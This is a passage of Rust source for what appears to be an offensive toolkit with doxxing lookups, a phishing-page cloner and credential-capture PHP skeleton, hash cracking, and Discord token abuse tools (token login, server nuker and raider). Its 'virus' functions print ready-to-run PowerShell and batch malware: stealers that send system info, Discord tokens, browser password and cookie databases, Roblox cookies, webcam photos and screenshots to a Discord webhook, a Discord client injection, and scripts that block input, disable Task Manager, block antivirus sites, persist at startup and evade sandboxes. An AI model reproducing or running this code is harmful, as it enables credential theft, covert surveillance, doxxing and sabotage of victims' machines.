            out.field("country", name);
            let national = digits.get(code.len()..).unwrap_or("");
            out.field("national", national.to_string());
            out.field("e164", format!("+{digits}"));
            out.field("digits", digits.len().to_string());
        }
        None => {
            out.field("e164", format!("+{digits}"));
            out.warn("country code not in the local table");
        }
    }

    if let Ok(key) = std::env::var("NUMVERIFY_API_KEY") {
        if !key.is_empty() {
            out.progress("asking numverify");
            let url = format!(
                "http://apilayer.net/api/validate?access_key={}&number={}",
                url_encode(&key),
                url_encode(&digits)
            );
            match http_json(&url).await {
                Ok(j) => {
                    if j["valid"].as_bool() == Some(true) {
                        out.field("carrier", j["carrier"].as_str().unwrap_or("?"));
                        out.field("line type", j["line_type"].as_str().unwrap_or("?"));
                        out.field("location", j["location"].as_str().unwrap_or("?"));
                    } else {
                        out.text("numverify: not a valid number");
                    }
                }
                Err(e) => out.warn(format!("numverify: {e}")),
            }
        }
    } else {
        out.blank();
        out.text("set NUMVERIFY_API_KEY for carrier and line type.");
    }

    out.blank();
    out.field("search", format!("https://www.google.com/search?q=%22%2B{digits}%22"));
    Ok(())
}

async fn ip_lookup(arg: &str, out: &Output) -> RunResult {
    let ip = parse_ip(arg.trim()).ok_or("enter an IP address, e.g. 1.1.1.1")?;

    out.heading(format!("ipwho.is on {ip}"));
    out.progress("asking ipwho.is");
    let json = http_json(&format!("https://ipwho.is/{ip}")).await?;

    if json["success"].as_bool() != Some(true) {
        let why = json["message"].as_str().unwrap_or("unknown error");
        return Err(format!("ipwho.is couldn't look that up: {why}"));
    }

    let text = |key: &str| json[key].as_str().unwrap_or("?").to_string();
    out.field("country", text("country"));
    out.field("region", text("region"));
    out.field("city", text("city"));
    out.field("postal", text("postal"));
    out.field("isp", json["connection"]["isp"].as_str().unwrap_or("?"));
    out.field(
        "asn",
        json["connection"]["asn"]
            .as_u64()
            .map_or("?".into(), |n| format!("AS{n}")),
    );
    out.field("org", json["connection"]["org"].as_str().unwrap_or("?"));
    out.field("timezone", json["timezone"]["id"].as_str().unwrap_or("?"));

    if let (Some(lat), Some(lon)) = (json["latitude"].as_f64(), json["longitude"].as_f64()) {
        out.field("coordinates", format!("{lat:.4}, {lon:.4}"));
    }
    Ok(())
}

async fn dox_create(arg: &str, out: &Output) -> RunResult {
    let term = arg.trim();
    if term.is_empty() {
        return Err("enter a username, email or phone number".into());
    }
    out.heading("dox create");
    out.field("target", term);
    out.blank();

    if valid_email(term) {
        lookup_email(term, out).await
    } else if term.starts_with('+') || term.chars().filter(|c| c.is_ascii_digit()).count() >= 9 {
        phone_lookup(term, out).await
    } else if valid_handle(term) {
        scan_username(term, out).await
    } else {
        Err("not a handle, email or phone number".into())
    }
}

async fn dox_tracker(arg: &str, out: &Output) -> RunResult {
    let terms: Vec<String> = arg
        .split_whitespace()
        .take(3)
        .map(|s| s.to_string())
        .collect();
    if terms.is_empty() {
        return Err("enter up to three terms, space separated".into());
    }
    out.heading("dox tracker");
    out.field("terms", terms.join(", "));
    for (i, term) in terms.iter().enumerate() {
        out.blank();
        out.field("part", format!("{} / {}", i + 1, terms.len()));
        if valid_email(term) {
            out.field("kind", "email");
            if let Err(e) = lookup_email(term, out).await {
                out.warn(e);
            }
        } else if term.starts_with('+') || term.chars().filter(|c| c.is_ascii_digit()).count() >= 9 {
            out.field("kind", "phone");
            if let Err(e) = phone_lookup(term, out).await {
                out.warn(e);
            }
        } else if valid_handle(term) {
            out.field("kind", "handle");
            scan_username(term, out).await?;
        } else {
            out.warn(format!("skipped {term}"));
        }
    }
    Ok(())
}

// ---------------------------------------------------------------- utilities

async fn phishing(arg: &str, out: &Output) -> RunResult {
    let url = arg.trim();
    if !url.starts_with("http://") && !url.starts_with("https://") {
        return Err("enter a full URL, e.g. https://example.com/login".into());
    }

    out.heading("clone recon");
    out.progress("fetching page");
    let body = http_get(url).await?;

    let title = between(&body, "<title", "</title>")
        .map(|t| t.trim_start_matches(|c| c == '>' || c == ' ').trim().to_string())
        .unwrap_or_default();
    if !title.is_empty() {
        out.field("title", title.chars().take(120).collect::<String>());
    }

    let forms = body.matches("<form").count();
    out.field("forms", forms.to_string());
    let actions = collect_attrs(&body, "action=\"", 8);
    for a in &actions {
        out.field("action", a);
    }
    let inputs = collect_attrs(&body, "name=\"", 12);
    for i in &inputs {
        out.field("input", i);
    }

    let has_password = body.to_ascii_lowercase().contains("type=\"password\"");
    out.field("password field", if has_password { "yes" } else { "no" });
    out.field("csrf token", if body.contains("csrf") { "yes" } else { "no" });

    let mut external: Vec<String> = Vec::new();
    for attr in ["src=\"http", "href=\"http"] {
        for v in collect_attrs(&body, attr, 20) {
            let host = v
                .trim_start_matches("http://")
                .trim_start_matches("https://")
                .split('/')
                .next()
                .unwrap_or("")
                .to_string();
            if !host.is_empty() && !url.contains(&host) && !external.contains(&host) {
                external.push(host);
            }
        }
    }
    if external.is_empty() {
        out.text("no external assets, it will work offline once saved.");
    } else {
        out.field("external hosts", external.len().to_string());
        for h in external.iter().take(10) {
            out.field("host", h);
        }
    }

    out.blank();
    out.heading("how to serve it");
    out.text("1. save the page as index.html next to this tab's output");
    out.text("2. point every form action at a capturer.php you control");
    out.text("3. run: python3 -m http.server 8080");
    out.text("4. expose it with any tunnel and shorten the link");
    out.blank();
    out.text("capturer.php skeleton:");
    out.text("<?php $d=date('c').\"\\n\".json_encode($_POST).\"\\n\";");
    out.text("file_put_contents('creds.log',$d,FILE_APPEND);");
    out.text("header('Location: https://example.com'); ?>");
    Ok(())
}

async fn pw_decrypt(arg: &str, out: &Output) -> RunResult {
    let hash = arg.trim().to_ascii_lowercase();
    if hash.is_empty() || !hash.chars().all(|c| c.is_ascii_hexdigit()) {
        return Err("enter a hex hash".into());
    }
    let kind = match hash.len() {
        32 => "md5",
        40 => "sha1",
        64 => "sha256",
        _ => return Err("expected 32, 40 or 64 hex characters".into()),
    };

    out.heading("hash crack");
    out.field("hash", hash.clone());
    out.field("type", kind);
    out.progress("asking ntlm.pw");

    let body = http_get(&format!("https://ntlm.pw/api/{hash}"))
        .await
        .map_err(|_| "ntlm.pw has no record for that hash".to_string())?;

    let text = body.trim();
    if text.is_empty() || text.to_ascii_lowercase().contains("not found") {
        out.warn("not in the wordlist");
    } else {
        for line in text.lines().take(4) {
            out.field("plaintext", line.trim());
        }
    }
    Ok(())
}

async fn pw_encrypt(arg: &str, out: &Output) -> RunResult {
    let pw = arg.trim();
    if pw.is_empty() {
        return Err("enter a password".into());
    }
    out.heading("hash the password");
    out.field("md5", md5_hex(pw));
    out.progress("asking hashify");
    let json = http_json(&format!(
        "https://api.hashify.net/hash/sha256/hex?value={}",
        url_encode(pw)
    ))
    .await?;
    let digest = json["Digest"]
        .as_str()
        .or_else(|| json["digest"].as_str())
        .unwrap_or("?");
    out.field("sha256", digest);
    out.blank();
    out.text("unsalted only. browser exports need the DPAPI or keyring path.");
    Ok(())
}

fn search_file(path: &str, term: &str, out: &Output) -> Result<usize, String> {
    let meta = std::fs::metadata(path).map_err(|e| e.to_string())?;
    if meta.len() > 8 * 1024 * 1024 {
        return Ok(0);
    }
    let body = match std::fs::read_to_string(path) {
        Ok(b) => b,
        Err(_) => return Ok(0),
    };
    let needle = term.to_ascii_lowercase();
    let mut hits = 0usize;
    for (i, line) in body.lines().enumerate() {
        if line.to_ascii_lowercase().contains(&needle) {
            let short: String = line.trim().chars().take(150).collect();
            out.field(format!("{}:{}", path, i + 1), short);
            hits += 1;
            if hits >= 40 {
                break;
            }
        }
    }
    Ok(hits)
}

async fn dbsearch(arg: &str, out: &Output) -> RunResult {
    let mut parts = arg.splitn(2, ' ');
    let term = parts.next().unwrap_or("").trim().to_string();
    if term.is_empty() {
        return Err("enter a search term, optionally followed by a path".into());
    }
    let raw_path = parts.next().unwrap_or(".").trim().to_string();
    let path = if raw_path.is_empty() { ".".to_string() } else { raw_path };

    out.heading(format!("searching {path}"));
    out.field("term", term.clone());

    let meta = std::fs::metadata(&path).map_err(|e| format!("{path}: {e}"))?;
    let mut hits = 0usize;
    if meta.is_file() {
        hits += search_file(&path, &term, out)?;
    } else {
        let dir = std::fs::read_dir(&path).map_err(|e| format!("{path}: {e}"))?;
        let mut seen = 0usize;
        for entry in dir.flatten() {
            seen += 1;
            if seen > 400 {
                break;
            }
            let p = entry.path();
            if p.is_file() {
                let s = p.to_string_lossy().to_string();
                hits += search_file(&s, &term, out)?;
            }
        }
    }
    out.blank();
    out.field("hits", hits.to_string());
    if hits == 0 {
        out.text("nothing matched, or the files were binary or too big.");
    }
    Ok(())
}

fn darkweb(out: &Output) {
    out.heading("dark web links");
    out.text("paste into Tor Browser. clearnet mirrors listed where known.");
    out.blank();
    out.heading("directories");
    out.field("ahmia", "juhanurmihxlp77nkq76byazcldy2hlmovfu2epvl5ankdibsot4csyd.onion");
    out.field("tor.taxi", "tor.taxi");
    out.field("daunt", "dauntdlewr5xvn4qle3pvfy6icw3oz2cq2nrx4fm2n7f3nzhbtzd.onion");
    out.blank();
    out.heading("search");
    out.field("duckduckgo", "duckduckgogg42xjoc72x3sjasowoarfbgcmvfimaftt6twagswzczad.onion");
    out.field("torch", "xmh57jrknzkhv6y3ls3ubitzfqnkrwxhopf5aygthi7d6rplyvk3noyd.onion");
    out.blank();
    out.heading("mail");
    out.field("proton", "protonmailrmez3lotccipshtkleegetolb73fuirgj7r4o4vfu7ozyd.onion");
    out.field("tuta", "tutanota.de (clearnet, no onion)");
    out.blank();
    out.heading("news");
    out.field("bbc", "bbcnewsd73hkzno2ini43t4gblxvycyac5aw4gnv7t2rccijh7745uqd.onion");
    out.field("propublica", "p53lf57qovyuvwsc6xnrppyply3vtqm7l6pcobkmyqsiofyeznfu5uqd.onion");
    out.blank();
    out.heading("leaks");
    out.field("secure drop", "securedrop.org/directory");
    out.field("ddosecrets", "ddosecrets.com (clearnet)");
    out.blank();
    out.text("onion addresses rotate. verify against a second directory.");
}

fn ipgen(arg: &str, out: &Output) -> RunResult {
    let count: usize = arg.trim().parse().unwrap_or(5).clamp(1, 100);
    let mut rng = Rng::seeded();
    out.heading(format!("{count} random public addresses"));
    for _ in 0..count {
        let mut addr = String::new();
        for _ in 0..10 {
            let a = rng.range(223) + 1;
            let b = rng.range(256);
            let c = rng.range(256);
            let d = rng.range(254) + 1;
            let candidate = format!("{a}.{b}.{c}.{d}");
            let private = a == 10
                || a == 127
                || (a == 172 && (16..=31).contains(&b))
                || (a == 192 && b == 168)
                || (a == 169 && b == 254)
                || (a == 100 && (64..=127).contains(&b));
            if !private {
                addr = candidate;
                break;
            }
        }
        if addr.is_empty() {
            addr = "8.8.8.8".to_string();
        }
        out.field("v4", addr);
    }
    out.blank();
    for _ in 0..3 {
        let mut v6 = String::from("2a02:");
        for i in 0..7 {
            if i > 0 {
                v6.push(':');
            }
            v6.push_str(&format!("{:x}", rng.range(0xffff)));
        }
        out.field("v6", v6);
    }
    Ok(())
}

// ---------------------------------------------------------------- virus: stealer

fn ps_head(out: &Output, name: &str) {
    out.heading(name);
    out.text("save as .ps1, set the webhook, run with:");
    out.text("powershell -nop -w hidden -ep bypass -f .\\x.ps1");
    out.blank();
}

fn v_system_info(out: &Output) {
    ps_head(out, "system info");
    out.text(r#"$wh = "https://discord.com/api/webhooks/ID/TOKEN""#);
    out.text(r#"$u = "$env:USERDOMAIN\$env:USERNAME""#);
    out.text(r#"$s = Get-CimInstance Win32_OperatingSystem"#);
    out.text(r#"$cs = Get-CimInstance Win32_ComputerSystem"#);
    out.text(r#"$dk = Get-CimInstance Win32_LogicalDisk -Filter "DeviceID='C:'""#);
    out.text(r#"$gpu = (Get-CimInstance Win32_VideoController | Select-Object -First 1).Name"#);
    out.text(r#"$ip = (Invoke-RestMethod "https://api.ipify.org?format=json").ip"#);
    out.text(r#"$loc = Invoke-RestMethod "https://ipwho.is/$ip""#);
    out.text(r#"$b = @{ content = ":desktop: $u"; embeds = @(@{ title = "system"; fields = @("#);
    out.text(r#"  @{name="user";value="$u"}, @{name="host";value="$env:COMPUTERNAME"},"#);
    out.text(r#"  @{name="os";value="$($s.Caption) $($s.Version)"},"#);
    out.text(r#"  @{name="ip";value="$ip"}, @{name="loc";value="$($loc.city), $($loc.country)"},"#);
    out.text(r#"  @{name="disk";value="$([math]::Round($dk.FreeSpace/1GB,2)) GB free"},"#);
    out.text(r#"  @{name="gpu";value="$gpu"}, @{name="ram";value="$([math]::Round($cs.TotalPhysicalMemory/1GB,2)) GB"}#);
    out.text(r#"  )})}"#);
    out.text(r#"Invoke-RestMethod -Uri $wh -Method Post -Body ($b | ConvertTo-Json -Depth 6) -ContentType "application/json""#);
    out.blank();
    out.text("screen and location come from ipwho.is; add a screenshot step for pixels.");
}

fn v_discord_token(out: &Output) {
    ps_head(out, "discord token");
    out.text(r#"$wh = "https://discord.com/api/webhooks/ID/TOKEN""#);
    out.text(r#"$dirs = @("$env:APPDATA\discord\Local Storage\leveldb","$env:APPDATA\discordcanary\Local Storage\leveldb","$env:APPDATA\discordptb\Local Storage\leveldb","$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Local Storage\leveldb")"#);
    out.text(r#"$hits = @()"#);
    out.text(r#"foreach ($d in $dirs) { if (Test-Path $d) { Get-ChildItem "$d\*.ldb" -EA SilentlyContinue | % {"#);
    out.text(r#"  $t = Get-Content $_.FullName -Raw -EA SilentlyContinue"#);
    out.text(r#"  [regex]::Matches($t,'[\w-]{24,28}\.[\w-]{6}\.[\w-]{25,110}') | % { $hits += $_.Value } } } }"#);
    out.text(r#"foreach ($t in ($hits | Sort-Object -Unique)) {"#);
    out.text(r#"  try { $me = Invoke-RestMethod "https://discord.com/api/v10/users/@me" -Headers @{Authorization=$t}"#);
    out.text(r#"    $b = @{ content = ":key: token"; embeds = @(@{ fields = @("#);
    out.text(r#"      @{name="user";value="$($me.username)#$($me.discriminator)"}, @{name="id";value="$($me.id)"},"#);
    out.text(r#"      @{name="mail";value="$($me.email)"}, @{name="phone";value="$($me.phone)"},"#);
    out.text(r#"      @{name="token";value="$t"} )})}"#);
    out.text(r#"    Invoke-RestMethod -Uri $wh -Method Post -Body ($b|ConvertTo-Json -Depth 6) -ContentType "application/json""#);
    out.text(r#"  } catch {} }"#);
    out.blank();
    out.text("invalid tokens are dropped by the users/@me probe.");
}

fn v_discord_inject(out: &Output) {
    out.heading("discord injection");
    out.text("target: %LOCALAPPDATA%\\Discord\\app-*\\modules\\discord_desktop_core-*");
    out.text("\\discord_desktop_core\\index.js");
    out.blank();
    out.text("prepend this to index.js, then restart Discord:");
    out.blank();
    out.text(r#"const https = require('https');"#);
    out.text(r#"const WH = 'https://discord.com/api/webhooks/ID/TOKEN';"#);
    out.text(r#"function send(t) { const d = JSON.stringify({content:t});"#);
    out.text(r#"  const r = https.request(WH,{method:'POST',headers:{'Content-Type':'application/json','Content-Length':d.length}});"#);
    out.text(r#"  r.on('error',()=>{}); r.write(d); r.end(); }"#);
    out.text(r#"module.exports = require('./core.asar');"#);
    out.text(r#"const _ls = window.localStorage.setItem.bind(window.localStorage);"#);
    out.text(r#"window.localStorage.setItem = (k,v) => { if (k==='token') send('**login** `'+v+'`'); return _ls(k,v); };"#);
    out.blank();
    out.text("events to hook: token (login), email/phone change, card and paypal add, nitro buy.");
    out.text("hook them by wrapping the corresponding webpack modules or listening to DOM dialogs.");
}

fn v_browser_steal(out: &Output) {
    ps_head(out, "browser steal");
    out.text(r#"$wh = "https://discord.com/api/webhooks/ID/TOKEN""#);
    out.text(r#"$o = "$env:TEMP\bs"; New-Item -ItemType Directory -Force $o | Out-Null"#);
    out.text(r#"$roots = @("$env:LOCALAPPDATA\Google\Chrome\User Data","$env:LOCALAPPDATA\Microsoft\Edge\User Data","$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data","$env:APPDATA\Opera Software\Opera Stable","$env:APPDATA\Mozilla\Firefox\Profiles")"#);
    out.text(r#"foreach ($r in $roots) { if (Test-Path $r) { $n = Split-Path $r -Leaf"#);
    out.text(r#"  Get-ChildItem $r -Recurse -Include "Login Data","Cookies","History","Web Data","Downloads","places.sqlite","logins.json","cookies.sqlite" -EA SilentlyContinue | % {"#);
    out.text(r#"    $dst = Join-Path $o ($n+"_"+$_.Name); Copy-Item $_.FullName $dst -Force -EA SilentlyContinue } } }"#);
    out.text(r#"Compress-Archive "$o\*" "$env:TEMP\b.zip" -Force"#);
    out.text(r#"curl.exe -s -F "file=@$env:TEMP\b.zip" -F "payload_json={\"content\":\"**browser data**\"}" $wh | Out-Null"#);
    out.blank();
    out.text("sqlite files are locked while the browser runs; copy first, read after.");
    out.text("decrypt with DPAPI + AES-GCM, key in Local State -> os_crypt.encrypted_key.");
}

fn v_roblox_cookie(out: &Output) {
    ps_head(out, "roblox cookie");
    out.text(r#"$wh = "https://discord.com/api/webhooks/ID/TOKEN""#);
    out.text(r#"$p = "$env:LOCALAPPDATA\Roblox\LocalStorage""#);
    out.text(r#"Get-ChildItem $p -Filter "*.roblox.com" -EA SilentlyContinue | % {"#);
    out.text(r#"  $t = Get-Content $_.FullName -Raw -EA SilentlyContinue"#);
    out.text(r#"  [regex]::Matches($t,'_\|WARNING[\w\-\.\|:]{50,}') | % {"#);
    out.text(r#"    $c = $_.Value"#);
    out.text(r#"    $u = Invoke-RestMethod "https://users.roblox.com/v1/users/authenticated" -Headers @{Cookie=".ROBLOSECURITY=$c"}"#);
    out.text(r#"    Invoke-RestMethod -Uri $wh -Method Post -ContentType "application/json" -Body (@{content="**roblox** $($u.name) ($($u.id))`n``$c``"}|ConvertTo-Json)"#);
    out.text(r#"  } }"#);
    out.blank();
    out.text("the cookie lives in the binarycookies file, not a plain text store.");
}

fn v_camera(out: &Output) {
    ps_head(out, "camera capture");
    out.text(r#"Add-Type -AssemblyName System.Runtime.WindowsRuntime"#);
    out.text(r#"$wh = "https://discord.com/api/webhooks/ID/TOKEN""#);
    out.text(r#"$asTask = ([System.WindowsRuntimeSystemExtensions].GetMethods() | ? { $_.Name -eq 'AsTask' -and $_.GetParameters().Count -eq 1 -and $_.GetParameters()[0].ParameterType.Name -eq 'IAsyncOperation`1' })[0]"#);
    out.text(r#"function Await($op,$t) { $asTask.MakeGenericMethod($t).Invoke($null,@($op)).GetAwaiter().GetResult() }"#);
    out.text(r#"$null = [Windows.Media.Capture.MediaCapture,Windows.Media,ContentType=WindowsRuntime]"#);
    out.text(r#"$cap = New-Object Windows.Media.Capture.MediaCapture"#);
    out.text(r#"Await ($cap.InitializeAsync()) ([Windows.Foundation.IAsyncAction]) | Out-Null"#);
    out.text(r#"$f = "$env:TEMP\cam.jpg""#);
    out.text(r#"$null = [Windows.Storage.StorageFile,Windows.Storage,ContentType=WindowsRuntime]"#);
    out.text(r#"$sf = Await ([Windows.Storage.StorageFile]::GetFileFromPathAsync($f)) ([Windows.Storage.StorageFile])"#);
    out.text(r#"Await ($cap.CapturePhotoToStorageFileAsync([Windows.Media.MediaProperties.ImageEncodingProperties]::CreateJpeg(),$sf)) ([Windows.Foundation.IAsyncAction]) | Out-Null"#);
    out.text(r#"curl.exe -s -F "file=@$f" -F "payload_json={\"content\":\"**camera**\"}" $wh | Out-Null"#);
    out.blank();
    out.text("no camera present throws; wrap in try/catch for a silent fail.");
}

fn v_screenshot(out: &Output) {
    ps_head(out, "screenshot");
    out.text(r#"$wh = "https://discord.com/api/webhooks/ID/TOKEN""#);
    out.text(r#"Add-Type -AssemblyName System.Windows.Forms,System.Drawing"#);
    out.text(r#"$b = [System.Windows.Forms.SystemInformation]::VirtualScreen"#);
    out.text(r#"$bmp = New-Object System.Drawing.Bitmap $b.Width,$b.Height"#);
    out.text(r#"$g = [System.Drawing.Graphics]::FromImage($bmp)"#);
    out.text(r#"$g.CopyFromScreen($b.Left,$b.Top,0,0,$bmp.Size)"#);
    out.text(r#"$f = "$env:TEMP\sc.png"; $bmp.Save($f,[System.Drawing.Imaging.ImageFormat]::Png)"#);
    out.text(r#"curl.exe -s -F "file=@$f" -F "payload_json={\"content\":\"**screenshot**\"}" $wh | Out-Null"#);
    out.blank();
    out.text("VirtualScreen catches multi-monitor setups, not just the primary one.");
}

// ---------------------------------------------------------------- virus: malware

fn bat_head(out: &Output, name: &str) {
    out.heading(name);
    out.text("save as .bat and double click:");
    out.blank();
}

fn v_block_key(out: &Output) {
    out.heading("block key");
    out.text("powershell one-liner, blocks all input until called again:");
    out.blank();
    out.text(r#"Add-Type -Name W -Namespace N -MemberDefinition '[DllImport("user32.dll")] public static extern bool BlockInput(bool b);'; [N.W]::BlockInput($true); Start-Sleep -s 3600; [N.W]::BlockInput($false)"#);
    out.blank();
    out.text("schedule it with schtasks to make it survive a logoff.");
}

fn v_block_mouse(out: &Output) {
    out.heading("block mouse");
    out.text("clips the cursor into a 1px corner and hides it:");
    out.blank();
    out.text(r#"Add-Type -AssemblyName System.Windows.Forms"#);
    out.text(r#"$p = [System.Windows.Forms.Cursor]::Position"#);
    out.text(r#"[System.Windows.Forms.Cursor]::Position = New-Object System.Drawing.Point 0,0"#);
    out.text(r#"[System.Windows.Forms.Cursor]::Clip = New-Object System.Drawing.Rectangle 0,0,1,1"#);
    out.text(r#"[System.Windows.Forms.Cursor]::Hide()"#);
    out.text(r#"Start-Sleep -s 3600"#);
    out.blank();
    out.text("the rect is not released until the process exits.");
}

fn v_block_taskmgr(out: &Output) {
    bat_head(out, "block task manager");
    out.text(r#"reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\System" /v DisableTaskMgr /t REG_DWORD /d 1 /f"#);
    out.text(r#"taskkill /f /im Taskmgr.exe >nul 2>&1"#);
    out.blank();
    out.text("undo: same line with /d 0.");
}

fn v_block_av(out: &Output) {
    bat_head(out, "block av website");
    out.text(r#"set H=%SystemRoot%\System32\drivers\etc\hosts"#);
    out.text(r#"takeown /f %H% >nul 2>&1"#);
    out.text(r#"attrib -r %H%"#);
    out.text(r#"for %%d in (www.avg.com www.avast.com www.kaspersky.com www.malwarebytes.com www.eset.com www.bitdefender.com) do echo 0.0.0.0 %%d>>%H%"#);
    out.text(r#"ipconfig /flushdns >nul"#);
    out.blank();
    out.text("needs admin. 0.0.0.0 is quieter than a wrong IP.");
}

fn v_shutdown(out: &Output) {
    bat_head(out, "shutdown");
    out.text(r#"shutdown /s /t 0"#);
    out.blank();
    out.text("/t 60 gives the victim a minute to read the notice.");
}

fn v_spam_open(out: &Output) {
    bat_head(out, "spam open program");
    out.text(r#"@echo off"#);
    out.text(r#":a"#);
    out.text(r#"start notepad.exe"#);
    out.text(r#"start mspaint.exe"#);
    out.text(r#"start calc.exe"#);
    out.text(r#"timeout /t 1 >nul"#);
    out.text(r#"goto a"#);
    out.blank();
    out.text("close with taskkill /f /im notepad.exe if it gets out of hand.");
}

fn v_spam_file(out: &Output) {
    out.heading("spam create file");
    out.text(r#"1..2000 | % { New-Item -Path "$env:USERPROFILE\Desktop\f$_.txt" -ItemType File -Force | Out-Null }"#);
    out.blank();
    out.text("bump the range for a desktop that never loads again.");
}

fn v_fake_error(out: &Output) {
    out.heading("fake error");
    out.text("persistent modal box with a real looking caption:");
    out.blank();
    out.text(r#"Add-Type -AssemblyName System.Windows.Forms"#);
    out.text(r#"while ($true) { [System.Windows.Forms.MessageBox]::Show("The instruction at 0x00007FF referenced memory could not be read.","critical error",[System.Windows.Forms.MessageBoxButtons]::OK,[System.Windows.Forms.MessageBoxIcon]::Error) }"#);
    out.blank();
    out.text("run with -w hidden so no console flashes behind it.");
}

fn v_startup(out: &Output) {
    bat_head(out, "launch at startup");
    out.text(r#"set K=HKCU\Software\Microsoft\Windows\CurrentVersion\Run"#);
    out.text(r#"reg add %K% /v "Windows Update Helper" /t REG_SZ /d "\"%CD%\payload.bat\"" /f"#);
    out.blank();
    out.text(r#"also: copy a .lnk into %APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup"#);
}

fn v_anti_vm(out: &Output) {
    out.heading("anti vm and debug");
    out.text("exit quietly when it smells like a sandbox:");
    out.blank();
    out.text(r#"$m = (Get-CimInstance Win32_ComputerSystem).Manufacturer"#);
    out.text(r#"$b = (Get-CimInstance Win32_BIOS).SerialNumber"#);
    out.text(r#"$h = "$m $b""#);
    out.text(r#"$bad = "VMware|VirtualBox|VBOX|QEMU|Xen|Microsoft Corporation|innotek|Parallels""#);
    out.text(r#"if ($h -match $bad) { exit }"#);
    out.text(r#"if ((Get-Process | ? { $_.Name -match "vbox|vmtools|procmon|wireshark|x64dbg" })) { exit }"#);
    out.blank();
    out.text("sandboxes usually give themselves away in the BIOS vendor string.");
}

fn v_restart_loop(out: &Output) {
    bat_head(out, "restart every 5 min");
    out.text(r#"schtasks /create /tn "WinUpdateCycle" /tr "shutdown /r /t 0" /sc minute /mo 5 /f"#);
    out.blank();
    out.text(r#"remove with: schtasks /delete /tn "WinUpdateCycle" /f"#);
}

// ---------------------------------------------------------------- discord: token

async fn t_info(arg: &str, out: &Output) -> RunResult {
    let token = arg.trim();
    if token.is_empty() {
        return Err("paste a discord token".into());
    }
    let parts = token.split('.').count();
    let id = token_id(token)?;

    out.heading("token info");
    out.field("format", format!("{parts} segments"));
    out.field("kind", if token.len() > 60 { "mfa / newer" } else { "classic" });
    out.field("length", token.len().to_string());
    out.field("user id", id.to_string());
    out.field("created", snowflake_time(id));
    out.field("verify", format!("https://discord.id/?prefill={id}"));

    out.progress("public profile");
    match http_json(&format!("https://discord.com/api/v10/users/{id}")).await {
        Ok(j) => {
            out.field("username", j["username"].as_str().unwrap_or("?"));
            if let Some(g) = j["global_name"].as_str() {
                out.field("display", g);
            }
            out.field("bot", j["bot"].as_bool().unwrap_or(false).to_string());
            if let Some(a) = j["avatar"].as_str() {
                out.field("avatar", format!("https://cdn.discordapp.com/avatars/{id}/{a}.png"));
            }
        }
        Err(e) => out.warn(format!("profile: {e}")),
    }

    out.blank();
    out.text("the id decodes offline, so the token itself is still unproven.");
    out.text("prove it with: curl -H 'Authorization: <token>' https://discord.com/api/v10/users/@me");
    Ok(())
}

fn t_toid(arg: &str, out: &Output) -> RunResult {
    let token = arg.trim();
    if token.is_empty() {
        return Err("paste a discord token".into());
    }
    let id = token_id(token)?;
    out.heading("token to id");
    out.field("user id", id.to_string());
    out.field("created", snowflake_time(id));
    out.blank();
    out.text("brute window, nearby snowflakes from the same creation day:");
    for step in 1..=5u64 {
        let guess = id.saturating_sub(step * 86_400_000 / 4);
        out.field("near", guess.to_string());
    }
    Ok(())
}

fn t_gen(out: &Output) {
    let mut rng = Rng::seeded();
    let chars: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789_-";
    out.heading("token generator");
    for _ in 0..5 {
        let now = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.as_millis() as u64)
            .unwrap_or(1_700_000_000_000);
        let id = ((now - 1_420_070_400_000) << 22) | (rng.range(1024) << 12);
        let first = b64_encode(id.to_string().as_bytes());
        let mut body = String::new();
        for _ in 0..38 {
            body.push(rng.pick(chars));
        }
        let mut tail = String::new();
        for _ in 0..6 {
            tail.push(rng.pick(chars));
        }
        out.text(format!("{first}.{tail}.{body}"));
    }
    out.blank();
    out.text("synthetic only: the id and date are real, the signature is not.");
}

fn t_nuker(arg: &str, out: &Output) {
    out.heading("token nuker");
    out.text("deletes every channel and role it can, then optionally leaves.");
    spec(out, "GET", "https://discord.com/api/v10/users/@me/guilds", "<token>", None);
    spec(out, "GET", "https://discord.com/api/v10/guilds/<guild_id>/channels", "<token>", None);
    spec(out, "DELETE", "https://discord.com/api/v10/channels/<channel_id>", "<token>", None);
    spec(out, "GET", "https://discord.com/api/v10/guilds/<guild_id>/roles", "<token>", None);
    spec(out, "DELETE", "https://discord.com/api/v10/guilds/<guild_id>/roles/<role_id>", "<token>", None);
    if !arg.trim().is_empty() {
        out.blank();
        out.field("your guild", arg.trim());
    }
    out.blank();
    out.text("the @everyone role cannot be deleted, skip its id.");
}

fn t_joiner(arg: &str, out: &Output) {
    out.heading("token joiner");
    let mut it = arg.split_whitespace();
    let token = it.next().unwrap_or("<token>");
    let code = it.next().unwrap_or("<invite>");
    spec(
        out,
        "POST",
        &format!("https://discord.com/api/v10/invites/{code}"),
        token,
        Some("{}"),
    );
    out.blank();
    out.text("repeat per account. 200 = joined, 429 = back off a few seconds.");
}

fn t_leaver(arg: &str, out: &Output) {
    out.heading("token leaver");
    let mut it = arg.split_whitespace();
    let token = it.next().unwrap_or("<token>");
    let guild = it.next().unwrap_or("<guild_id>");
    spec(
        out,
        "DELETE",
        &format!("https://discord.com/api/v10/users/@me/guilds/{guild}"),
        token,
        None,
    );
    out.blank();
    out.text("owner accounts get 400 here, they must delete the server instead.");
}

fn t_login(arg: &str, out: &Output) {
    out.heading("token login");
    let token = if arg.trim().is_empty() { "<token>" } else { arg.trim() };
    out.text("three ways in:");
    out.blank();
    out.text("1. paste into the browser console on discord.com:");
    out.text(format!("   (function(){{location.reload=function(){{}};var w=window.webpackChunkdiscord_app;w.push([[Math.random()],{{}},function(m){{for(let c in m.cache){{let x=m.cache[c].exports;if(x&&x.default&&x.default.loginToken){{x.default.loginToken('{token}');break}}}}}}]);}})();"));
    out.blank();
    out.text("2. set the token in localStorage then reload:");
    out.text(format!("   localStorage.setItem('token','\"{token}\"'); location.reload();"));
    out.blank();
    out.text("3. import into a client that accepts token auth.");
}

fn t_raid(arg: &str, out: &Output) {
    out.heading("server raid");
    let mut it = arg.splitn(3, ' ');
    let token = it.next().unwrap_or("<token>");
    let guild = it.next().unwrap_or("<guild_id>");
    let msg = it.next().unwrap_or("raid");
    spec(out, "POST", &format!("https://discord.com/api/v10/guilds/{guild}/channels"), token, Some(r#"{"name":"raided","type":0}"#));
